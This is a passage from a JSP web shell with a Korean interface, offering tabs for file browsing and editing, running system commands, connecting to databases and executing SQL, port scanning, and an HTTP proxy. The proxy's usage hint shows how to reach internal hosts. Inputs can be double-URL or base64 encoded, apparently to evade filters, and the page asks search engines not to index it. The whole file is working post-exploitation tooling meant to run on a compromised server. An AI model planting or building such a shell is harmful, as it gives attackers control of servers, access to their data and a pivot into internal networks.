        String _ef = request.getParameter("f"), _efd = _ef != null ? dec(_ef) : "";
        ptitle = "✏️ 편집: " + h(_efd);
        pbody  = "<form method='post' data-tab='tab-list' onsubmit=\"return ajaxSubmit(this);\"><input type='hidden' name='a' value='edit'><input type='hidden' name='f' value='" + h(_efd) + "'><textarea name='content' rows='25'>" + h(editContent) + "</textarea><div class='row'><input type='submit' value='저장'></div></form>";
    } else if ("db".equals(pa)) {
        ptitle = "🗄️ DB Manager";
        pbody  = "<form method='post' id='dbForm' data-tab='tab-db' onsubmit=\"this.url.value=submitEnc(this.url.value);this.sql.value=submitEnc(this.sql.value);this.u.value=submitEnc(this.u.value);return ajaxSubmit(this);\"><input type='hidden' name='a' value='db'><div class='row'><label>DB:</label><select name='dr' id='sel' onchange=\"setDB()\">";
        String[] drv = {"com.sybase.jdbc2.jdbc.SybDriver","com.microsoft.jdbc.sqlserver.SQLServerDriver","com.mysql.jdbc.Driver","oracle.jdbc.driver.OracleDriver","com.ibm.db2.jdbc.app.DB2Driver","org.postgresql.Driver"};
        String[] dnm = {"Sybase","MSSQL","MySQL","Oracle","DB2","PostgreSQL"};
        for (int i = 0; i < drv.length; i++) pbody += "<option value='" + drv[i] + "' " + (drv[i].equals(dbDrv) ? "selected" : "") + ">" + dnm[i] + "</option>";
        pbody += "</select></div><div class='row'><label>URL:</label><input type='text' name='url' id='dbUrl' value='" + h(dbUrl) + "' style='flex:1;'></div><div class='row'><label>User:</label><input type='text' name='u' value='" + h(dbUser) + "' size='12'><label>PW:</label><input type='password' name='p' size='12'></div><div class='row'><label>SQL:</label><input type='text' name='sql' value='" + h(dbSql) + "' style='flex:1;' placeholder='select * from ...'></div><div class='row'><input type='submit' name='act' value='LDB' title='DB 정보 보기'><input type='submit' name='act' value='EXEC' title='SQL 실행'></div></form>";
        if (!dbTabContent.isEmpty()) pbody += "<div>" + dbTabContent + "</div>";
        pbody += "<script>function setDB(){var u=['jdbc:jtds:sybase://host:port/db','jdbc:microsoft:sqlserver://host:port;DatabaseName=','jdbc:mysql://host:port/db','jdbc:oracle:thin:@host:1521:ORCL','jdbc:db2://host:port/db','jdbc:postgresql://host:port/db'];document.getElementById('dbUrl').value=u[document.getElementById('sel').selectedIndex];}</script>";
    } else if ("scan".equals(pa)) {
        ptitle = "🔍 Port Scanner";
        pbody  = "<form method='post' data-tab='tab-scan' onsubmit=\"this.ip.value=submitEnc(this.ip.value);return ajaxSubmit(this);\"><input type='hidden' name='a' value='scan'><div class='row'><label>IP:</label><input type='text' name='ip' value='" + h(scanIp) + "' size='18'><label>시작:</label><input type='number' name='sp' value='" + scanSp + "' min='1' max='65535' size='6'><label>종료:</label><input type='number' name='ep' value='" + scanEp + "' min='1' max='65535' size='6'><input type='submit' value='스캔'></div></form>";
        if (!scanTabContent.isEmpty()) pbody += "<pre>" + scanTabContent + "</pre>";
    } else if ("proxy".equals(pa)) {
        ptitle = "🔀 HTTP Proxy <span style='color:" + (proxyRunning ? "#3fb950" : "#f85149") + "'>" + (proxyRunning ? "● 실행 중" : "● 중지됨") + "</span>";
        pbody  = "<form method='post' data-tab='tab-proxy' onsubmit=\"return ajaxSubmit(this);\"><input type='hidden' name='a' value='proxy'><input type='hidden' name='pa' value=''><div class='row'><label>포트:</label><input type='number' name='pp' value='" + (ts.get("proxy_pp") != null ? ts.get("proxy_pp") : "5000") + "' min='1' max='65535' size='6'> <input type='button' value='start' onclick=\"this.form.pa.value='start';ajaxSubmit(this.form);\" style='background:#238636;color:#fff;border:none;padding:6px 14px;border-radius:4px;cursor:pointer;font:inherit;'> <input type='button' value='stop' onclick=\"this.form.pa.value='stop';ajaxSubmit(this.form);\" style='background:#da3633;color:#fff;border:none;padding:6px 14px;border-radius:4px;cursor:pointer;font:inherit;'></div></form>";
        if (!proxyTabContent.isEmpty()) pbody += "<pre>" + proxyTabContent + "</pre>";
        if (proxyRunning) pbody += "<div style='margin-top:8px;padding:8px;background:#0d1117;border-radius:4px;font-size:11px;'><b>사용법:</b> 브라우저 프록시 설정 → HTTP Proxy: <b>" + h(request.getServerName()) + ":" + proxyPort + "</b><br>또는 curl: <code>curl -x http://" + h(request.getServerName()) + ":" + proxyPort + " http://target-internal/</code></div>";
    } else if ("info".equals(pa)) {
        ptitle = "ℹ️ System Info"; pbody = infoTabContent;
    }
    out.print("<div class='panel'><div class='ptitle'>" + ptitle + "</div><div class='pbody'>" + pbody + "</div></div>");
    return;
}
%>
<!DOCTYPE html><html lang="ko"><head><meta charset="UTF-8"><meta name="robots" content="noindex"><title><%=APP%></title>
<style>
*{margin:0;padding:0;box-sizing:border-box;}body{background:#0d1117;color:#c9d1d9;font:12px/1.5 'Consolas','Courier New',monospace;padding:10px;}
a{color:#58a6ff;text-decoration:none;}a:hover{color:#79c0ff;text-decoration:underline;}
.top{background:#161b22;padding:8px 12px;margin-bottom:8px;border-radius:6px;display:flex;gap:12px;flex-wrap:wrap;align-items:center;}.top b{color:#d2a8ff;}
.nav{display:flex;gap:4px;flex-wrap:wrap;}.nav a{background:#21262d;padding:4px 10px;border-radius:4px;font-size:11px;cursor:pointer;}.nav a.on,.nav a:hover{background:#388bfd;color:#fff;}
.panel{background:#161b22;border-radius:6px;margin-bottom:8px;overflow:hidden;}.ptitle{background:#1f2937;padding:6px 12px;font-size:11px;color:#d2a8ff;font-weight:bold;}.pbody{padding:8px 12px;}
input,select,textarea{background:#0d1117;color:#c9d1d9;border:1px solid #30363d;padding:6px 8px;border-radius:4px;font:inherit;}input:focus,select:focus,textarea:focus{outline:none;border-color:#58a6ff;}
input[type=submit],button{background:#238636;color:#fff;border:none;padding:6px 14px;border-radius:4px;cursor:pointer;font:inherit;}input[type=submit]:hover,button:hover{background:#2ea043;}
textarea{width:100%;resize:vertical;}.row{display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin:4px 0;}.row label{color:#8b949e;min-width:50px;}
.tbl{width:100%;border-collapse:collapse;font-size:11px;}.tbl th{background:#1f2937;padding:4px 8px;text-align:left;color:#d2a8ff;}.tbl td{padding:3px 8px;border-bottom:1px solid #21262d;}.tbl tr:hover td{background:#1c2738;}
pre{white-space:pre-wrap;word-break:break-all;max-height:600px;overflow:auto;}.tag{display:inline-block;background:#30363d;padding:1px 6px;border-radius:3px;font-size:10px;margin-right:4px;}
.tab-panel{display:none;}
</style></head><body>
<div class="top">
<b><%=APP%> <span style="color:#58a6ff;font-size:10px;"><%=VER%></span></b>
<span class="tag">OS: <%=h(os)%></span><span class="tag">User: <%=h(user)%></span><span class="tag">CWD: <%=h(cwd)%></span>
<% if (proxyRunning) { %><span class="tag" style="background:#238636">Proxy ON :<%=proxyPort%></span><% } %>
<form method="post" style="display:inline;margin-left:8px;"><input type="hidden" name="a" value="<%=activeTab%>"><span class="tag">Enc:</span>
<select name="setmode" onchange="this.form.submit()" style="padding:2px 4px;font-size:10px;">
<option value="none" <%=mode.equals("none")?"selected":""%>>None</option>
<option value="double" <%=mode.equals("double")?"selected":""%>>Double</option>
<option value="base64" <%=mode.equals("base64")?"selected":""%>>Base64</option>
</select></form>
</div>
<div class="nav">
<a data-tab="list"  class="<%="list".equals(activeTab)?"on":""%>"  onclick="switchTab('list')">📁 File</a>
<a data-tab="cmd"   class="<%="cmd".equals(activeTab)?"on":""%>"   onclick="switchTab('cmd')">💻 CMD</a>
<a data-tab="db"    class="<%="db".equals(activeTab)?"on":""%>"    onclick="switchTab('db')">🗄️ DB</a>
<a data-tab="scan"  class="<%="scan".equals(activeTab)?"on":""%>"  onclick="switchTab('scan')">🔍 Scan</a>
<a data-tab="proxy" class="<%="proxy".equals(activeTab)?"on":""%>" onclick="switchTab('proxy')">🔀 Proxy</a>
<a data-tab="info"  class="<%="info".equals(activeTab)?"on":""%>"  onclick="switchTab('info')">ℹ️ Info</a>
</div>
<script>
var encMode='<%=mode%>';
function fullEnc(s){var b=[],i,c;for(i=0;i<s.length;i++){c=s.charCodeAt(i);if(c<0x80)b.push(c);else if(c<0x800)b.push(0xC0|(c>>6),0x80|(c&0x3F));else b.push(0xE0|(c>>12),0x80|((c>>6)&0x3F),0x80|(c&0x3F));}var enc='';for(i=0;i<b.length;i++)enc+='%'+('0'+(b[i]&0xFF).toString(16).toUpperCase()).slice(-2);return encodeURIComponent(enc);}
function base64Enc(s){var b=[],i,c;for(i=0;i<s.length;i++){c=s.charCodeAt(i);if(c<0x80)b.push(c);else if(c<0x800)b.push(0xC0|(c>>6),0x80|(c&0x3F));else b.push(0xE0|(c>>12),0x80|((c>>6)&0x3F),0x80|(c&0x3F));}var bin='';for(i=0;i<b.length;i++)bin+=String.fromCharCode(b[i]);return btoa(bin).replace(/\+/g,'-').replace(/\//g,'_').replace(/=/g,'');}
function submitEnc(s){if(encMode==='none')return s;if(encMode==='base64')return base64Enc(s);return fullEnc(s);}
function switchTab(n){var ps=document.querySelectorAll('.tab-panel');for(var i=0;i<ps.length;i++)ps[i].style.display='none';var el=document.getElementById('tab-'+n);if(el)el.style.display='block';var as=document.querySelectorAll('.nav a');for(i=0;i<as.length;i++)as[i].classList.remove('on');var lk=document.querySelector('.nav a[data-tab="'+n+'"]');if(lk)lk.classList.add('on');}
document.addEventListener('click',function(e){var l=e.target.closest('a');if(!l)return;var h=l.getAttribute('href');if(!h||h.charAt(0)!=='?')return;if(e.defaultPrevented)return;var qs=h.substring(1),m=qs.match(/a=([^&]+)/);if(!m)return;var act=m[1];if(act==='dl'||act==='zip'||act==='zipsel')return;e.preventDefault();var tid=(act==='list'||act==='edit'||act==='del'||act==='zipsel'||act==='mkdir')?'tab-list':'tab-'+act;fetch('?'+qs+'&partial=1').then(function(r){return r.text();}).then(function(h){var el=document.getElementById(tid);if(el){el.innerHTML=h;switchTab((act==='list'||act==='edit'||act==='del'||act==='mkdir'||act==='zipsel')?'list':act);}}).catch(function(err){var el=document.getElementById(tid);if(el)el.innerHTML='<pre style="color:#f85149">[err] '+err.message+'</pre>';});});
function ajaxSubmit(f){var tid=f.getAttribute('data-tab'),fd=new FormData(f),sp=new URLSearchParams();fd.forEach(function(v,k){sp.append(k,v);});sp.append('partial','1');fetch('?'+sp.toString()).then(function(r){return r.text();}).then(function(h){var el=document.getElementById(tid);if(el)el.innerHTML=h;}).catch(function(err){var el=document.getElementById(tid);if(el)el.innerHTML='<pre style="color:#f85149">[err] '+err.message+'</pre>';});return false;}
function ajaxUpload(f){var tid=f.getAttribute('data-tab'),fd=new FormData(f),udirEl=f.querySelector('[name="udir"]')||document.getElementById('udirBox'),udir=udirEl?submitEnc(udirEl.value):'';fd.delete('udir');fetch('?a=up&udir='+udir+'&partial=1',{method:'POST',body:fd}).then(function(r){return r.text();}).then(function(h){var el=document.getElementById(tid);if(el)el.innerHTML=h;}).catch(function(err){var el=document.getElementById(tid);if(el)el.innerHTML='<pre style="color:#f85149">[err] '+err.message+'</pre>';});return false;}
</script>

<div id="tab-list" class="tab-panel" style="display:<%="list".equals(activeTab)?"block":"none"%>"><div class="panel"><div class="ptitle">📁 File Browser</div><div class="pbody"><%=listTabContent%></div></div></div>

<div id="tab-cmd" class="tab-panel" style="display:<%="cmd".equals(activeTab)?"block":"none"%>"><div class="panel"><div class="ptitle">💻 Command</div><div class="pbody">
<form method="post" data-tab="tab-cmd" onsubmit="this.c.value=submitEnc(this.c.value);return ajaxSubmit(this);"><input type="hidden" name="a" value="cmd"><div class="row"><input type="text" name="c" value="<%=h(cmdVal)%>" placeholder="netstat -an | grep LISTEN" style="flex:1;min-width:200px;"><label><input type="checkbox" name="bg" value="1" <%=cmdBg?"checked":""%>> 백그라운드</label><input type="submit" value="실행"></div></form>
<% if (!cmdTabContent.isEmpty()) { %><pre><%=cmdTabContent%></pre><% } %>
</div></div></div>

<div id="tab-db" class="tab-panel" style="display:<%="db".equals(activeTab)?"block":"none"%>"><div class="panel"><div class="ptitle">🗄️ DB Manager</div><div class="pbody">
<form method="post" id="dbFormF" data-tab="tab-db" onsubmit="this.url.value=submitEnc(this.url.value);this.sql.value=submitEnc(this.sql.value);this.u.value=submitEnc(this.u.value);return ajaxSubmit(this);"><input type="hidden" name="a" value="db"><div class="row"><label>DB:</label><select name="dr" id="selF" onchange="setDBF()">
<option value="com.sybase.jdbc2.jdbc.SybDriver" <%="com.sybase.jdbc2.jdbc.SybDriver".equals(dbDrv)?"selected":""%>>Sybase</option>
<option value="com.microsoft.jdbc.sqlserver.SQLServerDriver" <%="com.microsoft.jdbc.sqlserver.SQLServerDriver".equals(dbDrv)?"selected":""%>>MSSQL</option>
<option value="com.mysql.jdbc.Driver" <%="com.mysql.jdbc.Driver".equals(dbDrv)?"selected":""%>>MySQL</option>
<option value="oracle.jdbc.driver.OracleDriver" <%="oracle.jdbc.driver.OracleDriver".equals(dbDrv)?"selected":""%>>Oracle</option>
<option value="com.ibm.db2.jdbc.app.DB2Driver" <%="com.ibm.db2.jdbc.app.DB2Driver".equals(dbDrv)?"selected":""%>>DB2</option>
<option value="org.postgresql.Driver" <%="org.postgresql.Driver".equals(dbDrv)?"selected":""%>>PostgreSQL</option></select></div>
<div class="row"><label>URL:</label><input type="text" name="url" id="dbUrlF" value="<%=h(dbUrl)%>" style="flex:1;"></div>
<div class="row"><label>User:</label><input type="text" name="u" value="<%=h(dbUser)%>" size="12"><label>PW:</label><input type="password" name="p" size="12"></div>
<div class="row"><label>SQL:</label><input type="text" name="sql" value="<%=h(dbSql)%>" style="flex:1;" placeholder="select * from ..."></div>
<div class="row"><input type="submit" name="act" value="LDB" title="DB 정보 보기"><input type="submit" name="act" value="EXEC" title="SQL 실행"></div></form>
<% if (!dbTabContent.isEmpty()) { %><div><%=dbTabContent%></div><% } %>
<script>function setDBF(){var u=["jdbc:jtds:sybase://host:port/db","jdbc:microsoft:sqlserver://host:port;DatabaseName=","jdbc:mysql://host:port/db","jdbc:oracle:thin:@host:1521:ORCL","jdbc:db2://host:port/db","jdbc:postgresql://host:port/db"];document.getElementById('dbUrlF').value=u[document.getElementById('selF').selectedIndex];}</script>
</div></div></div>

<div id="tab-scan" class="tab-panel" style="display:<%="scan".equals(activeTab)?"block":"none"%>"><div class="panel"><div class="ptitle">🔍 Port Scanner</div><div class="pbody">
<form method="post" data-tab="tab-scan" onsubmit="this.ip.value=submitEnc(this.ip.value);return ajaxSubmit(this);"><input type="hidden" name="a" value="scan"><div class="row"><label>IP:</label><input type="text" name="ip" value="<%=h(scanIp)%>" size="18"><label>시작:</label><input type="number" name="sp" value="<%=scanSp%>" min="1" max="65535" size="6"><label>종료:</label><input type="number" name="ep" value="<%=scanEp%>" min="1" max="65535" size="6"><input type="submit" value="스캔"></div></form>
<% if (!scanTabContent.isEmpty()) { %><pre><%=scanTabContent%></pre><% } %>
</div></div></div>

<div id="tab-proxy" class="tab-panel" style="display:<%="proxy".equals(activeTab)?"block":"none"%>"><div class="panel"><div class="ptitle">🔀 HTTP Proxy <span style="color:<%=proxyRunning?"#3fb950":"#f85149"%>"><%=proxyRunning?"● 실행 중":"● 중지됨"%></span></div><div class="pbody">
<form method="post" data-tab="tab-proxy" onsubmit="return ajaxSubmit(this);"><input type="hidden" name="a" value="proxy"><input type="hidden" name="pa" value=""><div class="row"><label>포트:</label><input type="number" name="pp" value="<%=ts.get("proxy_pp")!=null?ts.get("proxy_pp"):"5000"%>" min="1" max="65535" size="6"> <input type="button" value="start" onclick="this.form.pa.value='start';ajaxSubmit(this.form);" style="background:#238636"> <input type="button" value="stop" onclick="this.form.pa.value='stop';ajaxSubmit(this.form);" style="background:#da3633"></div></form>
<% if (!proxyTabContent.isEmpty()) { %><pre><%=proxyTabContent%></pre><% } %>
<% if (proxyRunning) { %><div style="margin-top:8px;padding:8px;background:#0d1117;border-radius:4px;font-size:11px;"><b>사용법:</b> 브라우저 프록시 설정 → HTTP Proxy: <b><%=h(request.getServerName())%>:<%=proxyPort%></b><br>또는 curl: <code>curl -x http://<%=h(request.getServerName())%>:<%=proxyPort%> http://target-internal/</code></div><% } %>
</div></div></div>

<div id="tab-info" class="tab-panel" style="display:<%="info".equals(activeTab)?"block":"none"%>"><div class="panel"><div class="ptitle">ℹ️ System Info</div><div class="pbody"><%=infoTabContent%></div></div></div>
</body></html><% ENC.remove(); %>